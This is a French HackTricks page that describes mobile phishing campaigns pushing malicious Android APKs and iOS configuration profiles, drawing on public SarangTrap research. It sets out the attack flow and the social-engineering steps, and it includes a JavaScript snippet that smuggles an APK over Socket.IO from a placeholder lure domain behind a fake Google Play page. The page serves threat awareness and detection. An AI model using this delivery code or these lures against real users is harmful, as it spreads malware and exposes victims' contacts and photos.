# <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Hameçonnage mobile et distribution d’applications malveillantes (Android et iOS)

{{#include ../../banners/hacktricks-training.md}}

> [!INFO]
> Cette page présente les techniques utilisées par les acteurs malveillants pour diffuser des **APK Android malveillants** et des **profils de configuration mobile iOS** par hameçonnage (SEO, ingénierie sociale, fausses boutiques, applications de rencontre, etc.).
> Le contenu est adapté de la campagne SarangTrap révélée par Zimperium zLabs (2025) et d’autres recherches publiques.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="attack-flow"></span>Déroulement de l’attaque

1. **Infrastructure de SEO et d’hameçonnage**
   * Enregistrer des dizaines de noms de domaine ressemblants (rencontres, partage de fichiers dans le cloud, services automobiles…).  
     – Utiliser des mots-clés et des émojis dans la langue locale dans l’élément `<title>` pour améliorer le classement sur Google.  
     – Héberger *à la fois* les instructions d’installation Android (`.apk`) et iOS sur la même page de destination.
2. **Téléchargement de première étape**
   * Android : lien direct vers un APK *non signé* ou provenant d’une « boutique tierce ».  
   * iOS : `itms-services://` ou lien HTTPS en clair vers un profil **mobileconfig** malveillant (voir ci-dessous).
3. **Comportement post-installation sur Android**
   * L’exécution conditionnée par C2, l’abus des autorisations, les contournements de dropper, la collecte en arrière-plan et d’autres comportements malveillants post-installation sont abordés dans la page dédiée à la post-exploitation des malwares Android ci-dessous.
4. **Technique de diffusion sur iOS**
   * Un seul **profil de configuration mobile** peut demander `PayloadType=com.apple.sharedlicenses`, `com.apple.managedConfiguration`, etc., afin d’inscrire l’appareil dans un système de supervision de type « MDM ».  
   * Instructions d’ingénierie sociale :
     1. Ouvrir Réglages ➜ *Profil téléchargé*.
     2. Toucher *Installer* trois fois (captures d’écran sur la page d’hameçonnage).  
     3. Faire confiance au profil non signé ➜ l’attaquant obtient les droits d’accès aux *Contacts* et aux *Photos* sans examen par l’App Store.
5. **Charge utile Web Clip iOS (icône d’application d’hameçonnage)**
   * Les charges utiles `com.apple.webClip.managed` peuvent **épingler une URL d’hameçonnage sur l’écran d’accueil** avec une icône et un libellé personnalisés.
   * Les Web Clips peuvent s’exécuter en **plein écran** (masquant l’interface du navigateur) et être définis comme **impossibles à supprimer**, ce qui oblige la victime à supprimer le profil pour retirer l’icône.<sup>[[3]](#references)</sup>
6. **Couche réseau**
   * HTTP en clair, souvent sur le port 80, avec un en-tête HOST tel que `api.<phishingdomain>.com`.
   * `User-Agent: Dalvik/2.1.0 (Linux; U; Android 13; Pixel 6 Build/TQ3A.230805.001)` (pas de TLS → facile à repérer).

## <span class="translation-source-anchor" id="android-malware-post-exploitation"></span>Post-exploitation de logiciels malveillants Android

Pour les techniques de malveillance Android après l’installation, comme le C2, l’abus des services d’accessibilité, les superpositions, l’automatisation ATS, le chargement de DEX par étapes, les SMS surtaxés et la persistance, voir :

{{#ref}}
../basic-forensic-methodology/android-malware-post-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="socketiowebsocket-based-apk-smuggling--fake-google-play-pages"></span>Contournement de la distribution d’APK par Socket.IO/WebSocket et fausses pages Google Play

Les attaquants remplacent de plus en plus les liens statiques vers des APK par un canal Socket.IO/WebSocket intégré à des leurres imitant Google Play. Cela dissimule l’URL de la charge utile, contourne les filtres d’URL et d’extension, et préserve une expérience d’installation réaliste.<sup>[[2]](#references)[[4]](#references)</sup>

Flux client typique observé sur le terrain :

<details>
<summary>Faux téléchargeur Play par Socket.IO (JavaScript)</summary>

```javascript
// Open Socket.IO channel and request payload
const socket = io("wss://<lure-domain>/ws", { transports: ["websocket"] });
socket.emit("startDownload", { app: "com.example.app" });

// Accumulate binary chunks and drive fake Play progress UI
const chunks = [];
socket.on("chunk", (chunk) => chunks.push(chunk));
socket.on("downloadProgress", (p) => updateProgressBar(p));

// Assemble APK client‑side and trigger browser save dialog
socket.on("downloadComplete", () => {
  const blob = new Blob(chunks, { type: "application/vnd.android.package-archive" });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url; a.download = "app.apk"; a.style.display = "none";
  document.body.appendChild(a); a.click();
});
```

</details>

Pourquoi cette technique échappe aux contrôles simples :
- Aucune URL statique d’APK n’est exposée ; la charge utile est reconstituée en mémoire à partir des trames WebSocket.
- Les filtres d’URL, de type MIME et d’extension qui bloquent les réponses directes en .apk peuvent ne pas détecter les données binaires acheminées par WebSockets/Socket.IO.
- Les robots d’exploration et les environnements d’analyse d’URL qui n’exécutent pas les WebSockets ne récupéreront pas la charge utile.

Voir également les techniques et outils WebSocket :

{{#ref}}
../../pentesting-web/websocket-attacks.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Références

- [1] [La face sombre de la romance : campagne d’extorsion SarangTrap](https://zimperium.com/blog/the-dark-side-of-romance-sarangtrap-extortion-campaign)
- [2] [Socket.IO](https://socket.io)
- [3] [Paramètres de charge utile des Web Clips pour les appareils Apple](https://support.apple.com/guide/deployment/web-clips-payload-settings-depbc7c7808/web)
- [4] [Cheval de Troie bancaire ciblant les utilisateurs Android indonésiens et vietnamiens](https://dti.domaintools.com/banker-trojan-targeting-indonesian-and-vietnamese-android-users/)

{{#include ../../banners/hacktricks-training.md}}
